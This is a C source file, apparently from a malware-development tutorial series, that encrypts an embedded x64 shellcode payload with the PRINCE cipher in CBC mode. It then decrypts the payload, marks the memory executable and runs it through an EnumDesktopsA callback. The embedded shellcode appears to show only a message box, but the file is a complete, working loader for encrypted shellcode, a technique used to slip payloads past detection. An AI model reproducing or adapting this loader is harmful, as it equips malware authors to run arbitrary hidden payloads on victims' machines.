/*
 * hack.c - PRINCE payload encryption/decryption and execution
 * author: @cocomelonc
 */
#include <inttypes.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <windows.h>

#if !defined(_WIN64)
#error Build this example for Windows x64.
#endif

#define KEY0 UINT64_C(0x0123456789abcdef)
#define KEY1 UINT64_C(0xfedcba9876543210)
#define IV UINT64_C(0x1234567890abcdef)
#define PAYLOAD_SIZE (sizeof(payload) - 1u)
#define PADDED_SIZE ((PAYLOAD_SIZE / 8u + 1u) * 8u)

static const uint8_t payload[] =
  "\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xd0\x00\x00\x00\x41"
  "\x51\x41\x50\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60"
  "\x3e\x48\x8b\x52\x18\x3e\x48\x8b\x52\x20\x3e\x48\x8b\x72"
  "\x50\x3e\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9\x48\x31\xc0\xac"
  "\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2"
  "\xed\x52\x41\x51\x3e\x48\x8b\x52\x20\x3e\x8b\x42\x3c\x48"
  "\x01\xd0\x3e\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x6f"
  "\x48\x01\xd0\x50\x3e\x8b\x48\x18\x3e\x44\x8b\x40\x20\x49"
  "\x01\xd0\xe3\x5c\x48\xff\xc9\x3e\x41\x8b\x34\x88\x48\x01"
  "\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41\x01"
  "\xc1\x38\xe0\x75\xf1\x3e\x4c\x03\x4c\x24\x08\x45\x39\xd1"
  "\x75\xd6\x58\x3e\x44\x8b\x40\x24\x49\x01\xd0\x66\x3e\x41"
  "\x8b\x0c\x48\x3e\x44\x8b\x40\x1c\x49\x01\xd0\x3e\x41\x8b"
  "\x04\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58"
  "\x41\x59\x41\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41"
  "\x59\x5a\x3e\x48\x8b\x12\xe9\x49\xff\xff\xff\x5d\x49\xc7"
  "\xc1\x00\x00\x00\x00\x3e\x48\x8d\x95\x1a\x01\x00\x00\x3e"
  "\x4c\x8d\x85\x25\x01\x00\x00\x48\x31\xc9\x41\xba\x45\x83"
  "\x56\x07\xff\xd5\xbb\xe0\x1d\x2a\x0a\x41\xba\xa6\x95\xbd"
  "\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
  "\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
  "\xd5\x4d\x65\x6f\x77\x2d\x6d\x65\x6f\x77\x21\x00\x3d\x5e"
  "\x2e\x2e\x5e\x3d\x00";

static const uint64_t round_constants[12] = {
  UINT64_C(0x0000000000000000), UINT64_C(0x13198a2e03707344),
  UINT64_C(0xa4093822299f31d0), UINT64_C(0x082efa98ec4e6c89),
  UINT64_C(0x452821e638d01377), UINT64_C(0xbe5466cf34e90c6c),
  UINT64_C(0x7ef84f78fd955cb1), UINT64_C(0x85840851f1ac43aa),
  UINT64_C(0xc882d32f25323c54), UINT64_C(0x64a51195e0e3610d),
  UINT64_C(0xd3b5a399ca0c2399), UINT64_C(0xc0ac29b7c97c50dd)
};

static const uint8_t sbox[16] = {
  0x0b, 0x0f, 0x03, 0x02, 0x0a, 0x0c, 0x09, 0x01,
  0x06, 0x07, 0x08, 0x00, 0x0e, 0x05, 0x0d, 0x04
};

static const uint8_t inverse_sbox[16] = {
  0x0b, 0x07, 0x03, 0x02, 0x0f, 0x0d, 0x08, 0x09,
  0x0a, 0x06, 0x04, 0x00, 0x05, 0x0e, 0x0c, 0x01
};

static const uint16_t m16[2][16] = {
  {0x0111, 0x2220, 0x4404, 0x8088, 0x1011, 0x0222, 0x4440, 0x8808,
   0x1101, 0x2022, 0x0444, 0x8880, 0x1110, 0x2202, 0x4044, 0x0888},
  {0x1110, 0x2202, 0x4044, 0x0888, 0x0111, 0x2220, 0x4404, 0x8088,
   0x1011, 0x0222, 0x4440, 0x8808, 0x1101, 0x2022, 0x0444, 0x8880}
};

static uint64_t s_layer(uint64_t state, const uint8_t box[16]) {
  uint64_t result = 0;
  for (unsigned int i = 0; i < 16; i++)
    result |= (uint64_t)box[(state >> (i * 4u)) & 0x0fu] << (i * 4u);
  return result;
}

static uint64_t multiply_m16(uint16_t input, unsigned int matrix) {
  uint64_t result = 0;
  for (unsigned int i = 0; i < 16; i++)
    if ((input >> i) & 1u) result ^= m16[matrix][i];
  return result;
}

static uint64_t m_prime(uint64_t state) {
  uint64_t chunk0 = multiply_m16((uint16_t)state, 0);
  uint64_t chunk1 = multiply_m16((uint16_t)(state >> 16), 1);
  uint64_t chunk2 = multiply_m16((uint16_t)(state >> 32), 1);
  uint64_t chunk3 = multiply_m16((uint16_t)(state >> 48), 0);
  return chunk0 | (chunk1 << 16) | (chunk2 << 32) | (chunk3 << 48);
}

static uint64_t shift_rows(uint64_t state, int inverse) {
  const uint64_t row_mask = UINT64_C(0xf000f000f000f000);
  uint64_t result = state & row_mask;
  for (unsigned int i = 1; i < 4; i++) {
    uint64_t row = state & (row_mask >> (4u * i));
    unsigned int shift = inverse ? i * 16u : 64u - i * 16u;
    result |= (row >> shift) | (row << (64u - shift));
  }
  return result;
}

static uint64_t m_layer(uint64_t state) {
  return shift_rows(m_prime(state), 0);
}

static uint64_t inverse_m_layer(uint64_t state) {
  return m_prime(shift_rows(state, 1));
}

static uint64_t prince_core(uint64_t state, uint64_t key) {
  state ^= key ^ round_constants[0];
  for (unsigned int round = 1; round < 6; round++)
    state = m_layer(s_layer(state, sbox)) ^ key ^ round_constants[round];

  state = s_layer(state, sbox);
  state = m_prime(state);
  state = s_layer(state, inverse_sbox);

  for (unsigned int round = 6; round < 11; round++)
    state = s_layer(inverse_m_layer(state ^ key ^ round_constants[round]),
                    inverse_sbox);
  return state ^ key ^ round_constants[11];
}

static uint64_t prince_k0_prime(uint64_t key) {
  return ((key >> 1) | (key << 63)) ^ (key >> 63);
}

static uint64_t prince_encrypt(uint64_t block, uint64_t key0, uint64_t key1) {
  return prince_core(block ^ key0, key1) ^ prince_k0_prime(key0);
}

static uint64_t prince_decrypt(uint64_t block, uint64_t key0, uint64_t key1) {
  const uint64_t alpha = UINT64_C(0xc0ac29b7c97c50dd);
  return prince_core(block ^ prince_k0_prime(key0), key1 ^ alpha) ^ key0;
}

static uint64_t load_be64(const uint8_t bytes[8]) {
  uint64_t value = 0;
  for (unsigned int i = 0; i < 8; i++) value = (value << 8) | bytes[i];
  return value;
}

static void store_be64(uint64_t value, uint8_t bytes[8]) {
  for (unsigned int i = 0; i < 8; i++)
    bytes[i] = (uint8_t)(value >> (56u - 8u * i));
}

static void encrypt_payload(const uint8_t *plain, uint8_t *cipher) {
  uint64_t previous = IV;
  for (size_t offset = 0; offset < PADDED_SIZE; offset += 8u) {
    uint64_t block = load_be64(plain + offset) ^ previous;
    uint64_t encrypted = prince_encrypt(block, KEY0, KEY1);
    store_be64(encrypted, cipher + offset);
    previous = encrypted;
  }
}

static void decrypt_payload(const uint8_t *cipher, uint8_t *plain) {
  uint64_t previous = IV;
  for (size_t offset = 0; offset < PADDED_SIZE; offset += 8u) {
    uint64_t encrypted = load_be64(cipher + offset);
    store_be64(prince_decrypt(encrypted, KEY0, KEY1) ^ previous, plain + offset);
    previous = encrypted;
  }
}

static void print_hex(const char *label, const uint8_t *data, size_t length) {
  printf("%s", label);
  for (size_t i = 0; i < length; i++) {
    printf("%02x", data[i]);
    if ((i + 1u) % 16u == 0 || i + 1u == length) printf("\n");
    else printf(" ");
  }
}

static int check_zero_vector(void) {
  const uint64_t expected = UINT64_C(0x818665aa0d02dfda);
  uint64_t encrypted = prince_encrypt(0, 0, 0);
  return encrypted == expected && prince_decrypt(encrypted, 0, 0) == 0;
}

int main(void) {
  uint8_t padded[PADDED_SIZE];
  uint8_t ciphertext[PADDED_SIZE];
  uint8_t decoded[PADDED_SIZE];
  const size_t padding = PADDED_SIZE - PAYLOAD_SIZE;

  if (!check_zero_vector()) {
    fputs("PRINCE known-answer check failed\n", stderr);
    return 1;
  }
  puts("PRINCE zero-key test vector: 818665aa0d02dfda (OK)");
  printf("payload length: %zu bytes; PKCS#7 padding: %zu bytes\n",
         (size_t)PAYLOAD_SIZE, padding);

  memcpy(padded, payload, PAYLOAD_SIZE);
  memset(padded + PAYLOAD_SIZE, (int)padding, padding);
  encrypt_payload(padded, ciphertext);
  print_hex("PRINCE-CBC ciphertext: ", ciphertext, PADDED_SIZE);

  decrypt_payload(ciphertext, decoded);
  if (decoded[PADDED_SIZE - 1u] != padding) {
    fputs("padding check failed\n", stderr);
    return 1;
  }
  for (size_t i = PADDED_SIZE - padding; i < PADDED_SIZE; i++) {
    if (decoded[i] != padding) {
      fputs("padding check failed\n", stderr);
      return 1;
    }
  }
  if (memcmp(decoded, payload, PAYLOAD_SIZE) != 0) {
    fputs("payload round-trip failed\n", stderr);
    return 1;
  }

  print_hex("recovered payload: ", decoded, PAYLOAD_SIZE);
  printf("PRINCE-CBC round-trip: OK (%zu bytes)\n", (size_t)PAYLOAD_SIZE);

  void *memory = VirtualAlloc(NULL, PAYLOAD_SIZE,
    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
  if (memory == NULL) {
    fputs("VirtualAlloc failed\n", stderr);
    return 1;
  }
  memcpy(memory, decoded, PAYLOAD_SIZE);
  DWORD old_protection;
  if (!VirtualProtect(memory, PAYLOAD_SIZE, PAGE_EXECUTE_READ,
    &old_protection)) {
    fputs("VirtualProtect failed\n", stderr);
    VirtualFree(memory, 0, MEM_RELEASE);
    return 1;
  }
  FlushInstructionCache(GetCurrentProcess(), memory, PAYLOAD_SIZE);
  puts("running recovered Meow-meow payload via EnumDesktopsA");
  EnumDesktopsA(GetProcessWindowStation(), (DESKTOPENUMPROCA)memory, 0);
  VirtualFree(memory, 0, MEM_RELEASE);
  return 0;
}
